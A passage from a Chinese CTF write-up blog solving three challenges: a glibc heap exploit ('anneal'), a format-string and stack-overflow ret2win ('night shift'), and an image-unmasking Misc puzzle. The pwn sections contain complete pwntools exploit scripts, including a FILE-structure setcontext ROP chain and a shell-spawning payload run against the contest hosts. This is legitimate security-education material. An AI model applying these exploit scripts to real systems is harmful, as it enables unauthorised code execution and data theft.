假 wide 结构放在 ​`W`​：偏移 0 放二级栈 ​`W+0x100`​，0x18 和 0x30 清零，0xe0 放 ​`W+0x300`​，​`W+0x368`​ 写 setcontext。主 ROP 从 ​`W+0x100`​ 开始，先 ​`pop rsp; ret`​ 把栈弹到 ​`W+0x100`。

中间踩过一次布局打架：vtable 原来放在 ​`W+0x200`​，路径字符串从 ​`W+0x300`​ 排，ROP 链长到 0x2d8 就把 vtable 的 ​`+0x68`​ 槽覆盖了，exit 之后什么都没发生。把 vtable 挪到 ​`W+0x300`​、路径挪到 ​`W+0x3b0`​、read 缓冲区也放 ​`W+0x300`（那时 vtable 已经用完）就正常了。

链子先 ​`openat(AT_FDCWD, path, flags)`​ 依次试 ​`flag`​、​`/flag`​、​`./flag`​、​`/home/ctf/flag`​、​`/root/flag`​、​`flag.txt`​、​`/flag.txt`​，再 ​`read(3, W+0x300, 0x100)`​、​`write(1, ...)`​、​`exit_group`​。rdx 没有现成的 pop gadget，但 setcontext 最后会 ​`mov 0x88(%rdx),%rdx`​，正好把写在 ​`_lock` 里的 0x100 带进 rdx；0x100 当 openat 的 flags 是 O_NOCTTY，对普通文件无影响，当 read/write 的长度正好 0x100，syscall 本身不动 rdx。

gadget 都在附件 libc 里：pop rdi ​`0x10c08d`​、pop rsi ​`0x110b7d`​、pop rax ​`0xdd337`​、pop rsp ​`0x3c068`​、​`syscall; ret`​ ​`0x99096`。

完整脚本如下，​`local`​ 跑自带 loader，​`remote` 直接连服务。

```python
import struct, sys
from pwn import *

context.log_level = "error"
context.arch = "amd64"

OFF_UNSORTED = 0x204b20
OFF_STDOUT = 0x2055c0
OFF_WFILE = 0x203228
G_POP_RDI = 0x10c08d
G_POP_RSI = 0x110b7d
G_POP_RAX = 0xdd337
G_POP_RSP = 0x3c068
G_SYSCALL = 0x99096
G_SETCONTEXT = 0x4a960

FILL = 0xf8
BIG = 0x4f8
G200 = 0x1f8
AB = 0x1e8

def checksum(body):
    e = 0x6d3a9c1
    for b in body:
        e = ((e ^ b) * 0x1000193) & 0xffffffff
    return e & 0xffff

def encrypt(plain):
    out = bytearray(plain)
    st = 0xc3a5e197
    for i in range(len(out)):
        out[i] ^= (st >> ((i & 3) * 8)) & 0xff
        st = (st * 0x1000193 + i - 0x7ee3623b) & 0xffffffff
    return bytes(out)

class Asm:
    def __init__(self):
        self.code = bytearray()
        self.feeds = []
    def alloc(self, s, sz):
        self.code += bytes([0xa3, s]) + struct.pack("<H", sz)
    def fill(self, s, data=b""):
        self.code += bytes([0x17, s])
        self.feeds.append(data)
    def free(self, s):
        self.code += bytes([0x5c, s])
    def check(self, s):
        self.code += bytes([0x2e, s])
    def leak(self, s, off):
        self.code += bytes([0x91, s]) + struct.pack("<H", off)
    def leave(self):
        self.code += bytes([0xde])
    def payload(self):
        body = bytes(self.code)
        return encrypt(b"ANNL" + struct.pack("<H", checksum(body)) + body)

def build():
    a = Asm()
    for i in range(7):
        a.alloc(i, FILL)
        a.fill(i, bytes([0x40 + i]) * FILL)
    for i in range(7):
        a.free(i)
    a.alloc(0, BIG)
    a.alloc(1, G200)
    a.alloc(2, BIG)
    a.alloc(3, G200)
    a.alloc(4, AB)
    a.alloc(5, AB)
    a.alloc(6, G200)
    a.free(0)
    a.free(2)
    a.alloc(7, BIG)
    a.leak(7, 0)
    a.leak(7, 8)
    a.fill(4)
    a.fill(5)
    a.fill(6)
    a.check(4)
    a.free(5)
    a.alloc(0, G200)
    a.free(6)
    a.free(0)
    a.fill(4)
    a.alloc(0, G200)
    a.alloc(2, G200)
    a.fill(7)
    a.fill(2)
    a.leave()
    return a

def exploit(io):
    a = build()
    io.recvuntil(b"anneal\n", timeout=5)
    pl = a.payload()
    io.send(struct.pack("<I", len(pl)) + pl)
    for i in range(7):
        io.send(a.feeds[i])
    data = io.recvn(34, timeout=5)
    libc_leak = int(data[0:16], 16)
    L1 = int(data[17:33], 16)
    libc = libc_leak - OFF_UNSORTED
    A = L1 + 0x700
    F = A + 0xf0
    W = L1 - 0x6f0

    S = A + 0x1a0
    pa = bytearray(AB)
    pa[0:4] = b"QENQ"
    struct.pack_into("<Q", pa, 0xe0, 0)
    struct.pack_into("<Q", pa, 0xe8, 0x100)
    struct.pack_into("<Q", pa, 0xf0, S - 0x18)
    struct.pack_into("<Q", pa, 0xf8, S - 0x10)
    struct.pack_into("<Q", pa, 0x190, F)
    struct.pack_into("<Q", pa, 0x1e0, 0x100)
    io.send(bytes(pa))

    pb = bytearray(AB)
    struct.pack_into("<Q", pb, 0xf8, 0x101)
    io.send(bytes(pb))

    pg = bytearray(G200)
    struct.pack_into("<Q", pg, 8, 1)
    io.send(bytes(pg))

    pa2 = bytearray(AB)
    pa2[0:4] = b"QENQ"
    struct.pack_into("<Q", pa2, 0xe8, 0x201)
    struct.pack_into("<Q", pa2, 0xf0, (libc + OFF_STDOUT) ^ ((F + 0x10) >> 12))
    io.send(bytes(pa2))

    w = bytearray(BIG)
    struct.pack_into("<Q", w, 0x00, W + 0x100)
    struct.pack_into("<Q", w, 0xe0, W + 0x300)
    struct.pack_into("<Q", w, 0x368, libc + G_SETCONTEXT)
    p = 0x100
    def emit(*vals):
        nonlocal p
        for v in vals:
            struct.pack_into("<Q", w, p, v & 0xffffffffffffffff)
            p += 8
    paths = [b"flag", b"/flag", b"./flag", b"/home/ctf/flag", b"/root/flag",
             b"flag.txt", b"/flag.txt"]
    for i, path in enumerate(paths):
        emit(libc + G_POP_RDI, -100, libc + G_POP_RSI, W + 0x3b0 + i * 0x20,
             libc + G_POP_RAX, 257, libc + G_SYSCALL)
        w[0x3b0 + i * 0x20:0x3b0 + i * 0x20 + len(path) + 1] = path + b"\x00"
    emit(libc + G_POP_RDI, 3, libc + G_POP_RSI, W + 0x300,
         libc + G_POP_RAX, 0, libc + G_SYSCALL,
         libc + G_POP_RDI, 1, libc + G_POP_RSI, W + 0x300,
         libc + G_POP_RAX, 1, libc + G_SYSCALL,
         libc + G_POP_RAX, 231, libc + G_SYSCALL)
    io.send(bytes(w))

    f = bytearray(G200)
    struct.pack_into("<I", f, 0x00, 0x8000)
    struct.pack_into("<Q", f, 0x28, 1)
    struct.pack_into("<I", f, 0x70, 1)
    struct.pack_into("<Q", f, 0x88, 0x100)
    struct.pack_into("<Q", f, 0xa0, W)
    struct.pack_into("<Q", f, 0xa8, libc + G_POP_RSP)
    struct.pack_into("<Q", f, 0xd8, libc + OFF_WFILE)
    struct.pack_into("<Q", f, 0xe0, W + 0x380)
    io.send(bytes(f))

    out = io.recvall(timeout=5)
    return out.split(b"\x00")[0]

if __name__ == "__main__":
    if sys.argv[1] == "local":
        io = process(["./ld-linux-x86-64.so.2", "--library-path", ".", "./pwn"])
    else:
        io = remote(sys.argv[2], int(sys.argv[3]))
    print(exploit(io).decode(errors="replace").strip())
```

附件里没有 flag 文件，本地只能自己放一个测试值来验证整条链。

```shell
$ echo 'flag{local_test_anneal_1234}' > flag
$ python3 anneal_exp.py local
flag{local_test_anneal_1234}
```

连跑 10 次结果都一样。再用 socat 起一个 TCP 服务模拟远端，确认 socket 环境下 0/1/2 被占掉之后，open 出来的 flag 仍然落在 fd 3。

```shell
$ socat TCP-LISTEN:23457,reuseaddr,fork EXEC:"./ld-linux-x86-64.so.2 --library-path . ./pwn"
$ python3 anneal_exp.py remote 127.0.0.1 23457
flag{local_test_anneal_1234}
```

对题目给的服务跑一次，回显只有一行。

```shell
$ python3 anneal_exp.py remote <host> <port>
flag{s4mNBE7ADglZdWQwCbU7eCDR6KZg84b0}
```

flag{s4mNBE7ADglZdWQwCbU7eCDR6KZg84b0}

### night shift

`pwn.zip`​ 解压后只有一个文件 ​`pwn`​。​`file` 看它是 64 位 ELF，动态链接，符号没去掉。

```shell
$ unzip -o pwn.zip
Archive:  pwn.zip
  inflating: pwn
$ file pwn
pwn: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=6f434f73d5f84f660c6fbc18ec6e4828e3711fb4, not stripped
$ checksec --file=./pwn
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
$ nm -an pwn | grep -E ' (win|greet|report|main)$'
00000000004007b6 T win
00000000004007f8 T greet
000000000040086d T report
00000000004008c5 T main
$ strings -a pwn | grep -E 'Night|Nickname|Report|Filed|/bin/sh'
Night supervisor shell:
/bin/sh
Nickname:
Report:
Filed.
```

没 strip，​`nm`​ 直接给出四个符号。​`win`​ 在 ​`0x4007b6`​，​`greet`​ 在 ​`0x4007f8`​，​`report`​ 在 ​`0x40086d`​，​`main`​ 在 ​`0x4008c5`​。​`strings`​ 里同时有 ​`Night supervisor shell:`​ 和 ​`/bin/sh`​，先看 ​`win` 拿这两个字符串做什么。

```shell
$ objdump -d -M intel --disassemble=win pwn
00000000004007b6 <win>:
  4007cd: bf d4 09 40 00        mov    edi,0x4009d4
  4007d2: e8 59 fe ff ff        call   400630 <puts@plt>
  4007d7: bf ec 09 40 00        mov    edi,0x4009ec
  4007dc: e8 7f fe ff ff        call   400660 <system@plt>
  4007f6: c9                    leave
  4007f7: c3                    ret
$ objdump -s -j .rodata pwn
 4009d0 01000200 4e696768 74207375 70657276  ....Night superv
 4009e0 69736f72 20736865 6c6c3a00 2f62696e  isor shell:./bin
 4009f0 2f736800 4e69636b 6e616d65 3a005265  /sh.Nickname:.Re
```

`0x4009d4`​ 是 ​`Night supervisor shell:`​，​`0x4009ec`​ 是 ​`/bin/sh`​。​`win`​ 没有参数，先 ​`puts`​ 再 ​`system("/bin/sh")`​，把返回地址改成 ​`0x4007b6`​ 就能拿 shell。​`main`​ 里先 ​`call greet`​ 再 ​`call report`。

```shell
$ objdump -d -M intel --disassemble=main pwn
00000000004008c5 <main>:
  400922: e8 d1 fe ff ff        call   4007f8 <greet>
  400927: e8 41 ff ff ff        call   40086d <report>
```

按汇编还原成 C 大致是这样：

```c
void greet(void) {
    char buf[0x60];
    fgets(buf, 0x60, stdin);
    printf(buf);
}

void report(void) {
    char buf[0x48];
    read(0, buf, 0xf0);
    puts("Filed.");
}

void win(void) {
    puts("Night supervisor shell:");
    system("/bin/sh");
}
```

`greet`​ 的栈帧 ​`sub rsp,0x70`​，canary 存在 ​`rbp-0x8`​，缓冲区从 ​`rbp-0x70`​ 开始。​`fgets`​ 最多读 ​`0x60`​ 字节，随后 ​`printf(buf)`​ 直接把输入当格式串；​`0x60` 到不了 canary，但格式串可控。

`report`​ 的栈帧 ​`sub rsp,0x50`​，canary 也存在 ​`rbp-0x8`​，缓冲区从 ​`rbp-0x50`​ 开始。​`read(0, buf, 0xf0)`​ 最多读 ​`0xf0`​ 字节；缓冲区到 canary 是 ​`0x48`​，到返回地址是 ​`0x58`，足够盖住 canary、saved rbp 和返回地址。

```shell
$ objdump -d -M intel --disassemble=greet pwn
00000000004007f8 <greet>:
  4007fc: 48 83 ec 70           sub    rsp,0x70
  400809: 48 89 45 f8           mov    QWORD PTR [rbp-0x8],rax
  40080f: 48 8d 55 90           lea    rdx,[rbp-0x70]
  400818: b9 0c 00 00 00        mov    ecx,0xc
  400828: e8 03 fe ff ff        call   400630 <puts@plt>
  400834: 48 8d 45 90           lea    rax,[rbp-0x70]
  400838: be 60 00 00 00        mov    esi,0x60
  40083d: 48 89 c7              mov    rdi,rax
  400840: e8 5b fe ff ff        call   4006a0 <fgets@plt>
  400845: 48 8d 45 90           lea    rax,[rbp-0x70]
  400849: 48 89 c7              mov    rdi,rax
  40084c: b8 00 00 00 00        mov    eax,0x0
  400851: e8 1a fe ff ff        call   400670 <printf@plt>
$ objdump -d -M intel --disassemble=report pwn
000000000040086d <report>:
  400871: 48 83 ec 50           sub    rsp,0x50
  40087e: 48 89 45 f8           mov    QWORD PTR [rbp-0x8],rax
  40088e: 48 8d 45 b0           lea    rax,[rbp-0x50]
  400892: ba f0 00 00 00        mov    edx,0xf0
  400897: 48 89 c6              mov    rsi,rax
  40089a: bf 00 00 00 00        mov    edi,0x0
  40089f: e8 dc fe ff ff        call   400680 <read@plt>
```

canary 从 ​`greet`​ 的格式串漏。​`printf(buf)`​ 没有额外参数，​`%6$p`​ 对应的栈位置就是缓冲区起点；​`buf`​ 在 ​`rbp-0x70`​，canary 在 ​`rbp-0x8`​，相隔 ​`0x68`​，也就是 13 个 8 字节，位置是 ​`6+13=19`​，所以用 ​`%19$p`。

```shell
$ printf 'AAAA%%6$p.%%19$p.%%21$p\n' | ./pwn
Night shift logbook.
Nickname:
AAAA0x7024362541414141.0xe32ad2a7f814b800.0x400927
Report:
Filed.
```

`%6$p`​ 打出 ​`0x7024362541414141`​，正好是输入前 8 字节 ​`AAAA%6$p`​ 的小端；​`%19$p`​ 是 ​`0xe32ad2a7f814b800`​，最低字节 ​`00`​，就是 canary；​`%21$p`​ 是 ​`0x400927`​，是 ​`main`​ 里 ​`call report` 的下一条指令，说明栈位置没算错。

payload 按 ​`report`​ 的布局拼：​`0x48`​ 字节填充、8 字节 canary、8 字节 saved rbp、​`0x4007f7`​ 的 ​`ret`​、​`0x4007b6`​ 的 ​`win`​。​`report`​ 的 ​`ret`​ 之后栈是 16 字节对齐，先过一个 ​`ret`​ 再进 ​`win`​，​`system` 的栈对齐才正常。

```python
import re
import sys
import time

from pwn import context, flat, p64, remote

context.log_level = "error"

WIN = 0x4007B6
RET = 0x4007F7
cmd = sys.argv[3] if len(sys.argv) > 3 else "cat /flag.txt"

p = remote(sys.argv[1], int(sys.argv[2]), timeout=10)
p.recvuntil(b"Nickname:\n")
p.sendline(b"%19$p")
canary = int(p.recvline().strip(), 16)
p.recvuntil(b"Report:\n")
payload = flat({72: p64(canary), 80: p64(0), 88: p64(RET), 96: p64(WIN)})
p.send(payload.ljust(0xF0, b"B"))
p.recvuntil(b"Night supervisor shell:\n")
time.sleep(0.2)
p.sendline(cmd.encode() + b"; echo __END__")
out = p.recvuntil(b"__END__", timeout=8).decode(errors="replace")
m = re.search(r"flag\{[^}]+\}", out)
print(m.group(0) if m else out.replace("__END__", "").strip())
p.close()
```

脚本先在本地的同一份 ​`pwn`​ 上跑过，shell 正常，​`uid=0`，确认偏移和 canary 都对；接着连题目给的 nc 入口。

第一版最后执行的是 ​`cat /flag`​，靶机上没有这个文件；​`id`​ 也不存在，​`pwd`​ 是 ​`/`，说明容器很精简。

```shell
$ python3 solve.py <host> <port> 'echo __PWNED__; id; pwd; cat /flag 2>/dev/null'
__PWNED__
/bin/sh: 1: id: not found
/
```

把最后一句换成 ​`ls -la /`，看根目录有什么。

```shell
$ python3 solve.py <host> <port> 'ls -la /'
total 40
drwxr-xr-x  1 1000 1000   30 Oct 31 03:44 .
-rw-r--r--  1    0    0   39 Oct 31 03:44 flag.txt
-rwxr-xr-x  1    0    0 9144 Oct 27 14:22 pwn
-rwxr-xr-x  1    0    0  199 Aug 26  2021 run.sh
```

根目录下有 ​`flag.txt`​，​`39`​ 字节，权限 ​`-rw-r--r--`​，所有者和组都是 ​`0`​；​`/home`​ 和 ​`/root` 都不存在。flag 就在这个文件里。

```shell
$ python3 solve.py <host> <port> 'cat /flag.txt'
flag{0VJgHnPe0klUrZ8b9M0h3lLxmbTQLl23}
```

重连再读一次，值一样。

flag{0VJgHnPe0klUrZ8b9M0h3lLxmbTQLl23}

## Misc

在 WSL 的 Kali 里，把附件另存为 ​`/tmp/a.zip`​。先解包看帧数，再把前两帧并排放到 ​`frames.png` 里比较。

```bash
root@kali:/tmp$ unzip a.zip
Archive:  a.zip
  inflating: msk.webp
root@kali:/tmp$ webpmux -info msk.webp | sed -n '1p;4p'
Canvas size: 415 x 366
Number of frames: 128
root@kali:/tmp$ magick 'msk.webp[0-1]' +append frames.png
```

![29ffcee5-69b8-4f90-b109-bb084d4814fb](images/29ffcee5-69b8-4f90-b109-bb084d4814fb-20261216104726-giamkho.png)

这张动图有 128 帧。前两帧的文件图标和背景位置没变，色块边界却移了，先量一下边界间距。

取两帧都被遮住的区域，沿横、纵方向分别计算绿色通道的相邻像素差。把下面保存为 ​`edges.py`，打印平均绝对差大于 6 的边界坐标。

```python
import numpy as np
from PIL import Image

im = Image.open('msk.webp')
for i in (0, 1):
    im.seek(i)
    g = np.asarray(im, float)[121:245, 164:277, 1]
    for axis, start in [(1, 165), (0, 122)]:
        d = abs(np.diff(g, axis=axis)).mean(axis=1-axis)
        print(i, 'yx'[axis], np.flatnonzero(d > 6) + start)
```

```bash
root@kali:/tmp$ python3 edges.py
0 x [178 194 210 226 242 258 274]
0 y [127 143 159 175 191 207 223 239]
1 x [171 187 203 219 235 251 267]
1 y [141 157 173 189 205 221]
```

横纵相邻边界都差 16 像素，坐标对 16 取余得到两帧的网格偏移 ​`(2, 15)`​ 和 ​`(11, 13)`。同一片区域被切成了不同的块，可以把各帧的观测合起来。

每帧取跳变最强的行、列定位网格，用块中心 12×12 像素的亮度估计整个 16×16 区域的均值，跳过内部波动大的块。把下面保存为 ​`recover.py`，从灰图开始，每轮把实测均值与预测均值的差分摊回块内，再轻微平滑。

```python
import cv2
import numpy as np
from PIL import Image, ImageSequence
import matplotlib.pyplot as plt

s = np.zeros((144, 160), np.float32)
n = np.zeros_like(s)
offsets = set()
for f in ImageSequence.Iterator(Image.open('msk.webp')):
    a = np.asarray(f, np.float32)
    g = a[121:245, 164:277, 1]
    x = (165 + abs(np.diff(g, axis=1)).mean(0).argmax()) % 16
    y = (122 + abs(np.diff(g, axis=0)).mean(1).argmax()) % 16
    offsets.add((x, y))
    gray = cv2.cvtColor(a[112:256, 128:288], cv2.COLOR_RGB2GRAY)
    for j in range(y, 129, 16):
        for i in range(x, 145, 16):
            b = gray[j+2:j+14, i+2:i+14]
            if b.std() < 1.7:
                s[j, i] += b.mean()
                n[j, i] += 1

def box(a, k):
    return cv2.boxFilter(a, -1, (16, 16), anchor=(k, k), borderType=0)

m = s / np.maximum(n, 1)
u = p = np.full_like(m, 150)
for k in range(900):
    e = (m - box(p, 0)) * (n > 0)
    v = np.clip(p + 2.25 * (box(e, 15) + .00012 * cv2.Laplacian(p, -1)), 0, 255)
    p, u = v + k / (k + 3) * (v - u), v
err = (box(u, 0) - m)[n > 0]
print(f'offsets={len(offsets)} blocks={err.size} rmse={np.mean(err**2)**.5:.3f}')
np.save('label.npy', u)
plt.figure(figsize=(14, 6))
plt.imshow(u, 'gray', extent=(127.5,287.5,255.5,111.5), interpolation='nearest', vmin=95, vmax=247)
plt.xticks(range(145, 271, 5))
plt.yticks(range(155, 216, 5))
plt.axis((145, 270, 215, 155))
plt.savefig('label.png', bbox_inches='tight')
```

```bash
root@kali:/tmp$ python3 recover.py
offsets=100 blocks=7275 rmse=0.303
```

![05c5a025-1d0c-40f4-8cdb-7cea2ac00251](images/05c5a025-1d0c-40f4-8cdb-7cea2ac00251-20261216104803-0jppmvs.png)

100 种偏移覆盖了 7275 个块位置，重建图按原网格取均值后，均方根误差为 0.303。在 ​`label.png`​ 上，第一行开头像 ​`flag{`​，占宽约 39 像素（​`x=156…194`​），笔画顶端到基线约 14 像素（​`y=166…180`）。

图里像是 Windows 桌面文件名，我用本机的微软雅黑 UI 试排这五个字符，看看哪个字号同时符合宽度和高度。

```bash
root@kali:/tmp$ cp /mnt/c/Windows/Fonts/msyh.ttc .
root@kali:/tmp$ python3 -c "from PIL import ImageFont; print([(s, ImageFont.truetype('msyh.ttc',s,1).getbbox('flag{',anchor='ls')) for s in (17,18,19)])"
[(17, (0, -14, 37, 4)), (18, (0, -14, 39, 4)), (19, (0, -15, 41, 5))]
```

18 像素的字形宽 39 像素，顶端在基线上方 14 像素。按图上的刻度，第一行余下的范围是 ​`x=195…258`​，第二行是 ​`x=160…254`​，两条基线分别在 ​`y=180`​ 和 ​`y=203`。

有些笔画粘在一起，我让候选字形左右试移 1 像素，比较笔画和逐行亮度，按字宽加权后在每个落点保留总分最高的拼法。把下面保存为 ​`read.py`​，额外比较第二行 ​`x=172…182` 处的几个相似字符。

```python
import cv2, string
import numpy as np
from PIL import ImageFont, Image, ImageDraw

def hp(a):
    return a - cv2.GaussianBlur(a, (0, 0), 2.7)

def corr(a, b):
    return np.corrcoef(a.ravel(), b.ravel())[0, 1]

def score(a, b):
    return .75*corr(a, b) + .25*corr(a.mean(1), b.mean(1))

u = np.pad(hp(np.load('label.npy')), ((112, 0), (128, 0)))
font = ImageFont.truetype('msyh.ttc', 18, 1)
refs = {}
for c in string.ascii_letters + string.digits + '-_{}()':
    w = round(font.getlength(c))
    im = Image.new('L', (w+16, 36))
    ImageDraw.Draw(im).text((8, 22), c, 255, font, anchor='ls')
    t = hp(cv2.GaussianBlur(np.float32(im), (0, 0), 1.1))
    refs[c] = [t[6:27, i:i+w] for i in (7, 8, 9)]

for y, left, end in [(180, 195, 259), (203, 160, 255)]:
    best = {left: (0, '')}
    for x in range(left, end):
        if x not in best:
            continue
        total, text = best[x]
        for c, glyphs in refs.items():
            w = glyphs[0].shape[1]
            if x+w > end:
                continue
            b = u[y-16:y+5, x:x+w]
            s = max(score(a, b) for a in glyphs)
            best[x+w] = max(best.get(x+w, (-1e9, '')), (total+w*s, text+c))
    print(best[end][1])

b = u[187:208, 172:183]
for c in '68Bh':
    print(c, round(float(max(score(a, b) for a in refs[c])), 3))
```

```bash
root@kali:/tmp$ python3 read.py
m054ic
p64s3grid}
6 0.762
8 0.732
B 0.723
h 0.48
```

第二行第 2 位选得分最高的 ​`6`​。把两段依次接到 ​`flag{` 后面，换行处不加分隔符。

![1f3dc526-ff91-4d60-ab35-deb74c50fe18](images/1f3dc526-ff91-4d60-ab35-deb74c50fe18-20261216104639-zsb6x7f.png)

flag{m054icp64s3grid}

‍


---

> 作者: [lpppp](/)  
> URL: https://lpppp.xyz/posts/2026%E5%B9%B4%E6%B1%9F%E8%A5%BF%E7%9C%81%E7%AC%AC%E4%BA%94%E5%B1%8A%E8%B5%A3%E7%BD%91%E6%9D%AF%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E5%A4%A7%E8%B5%9B%E7%BA%BF%E4%B8%8A%E8%B5%9B/  

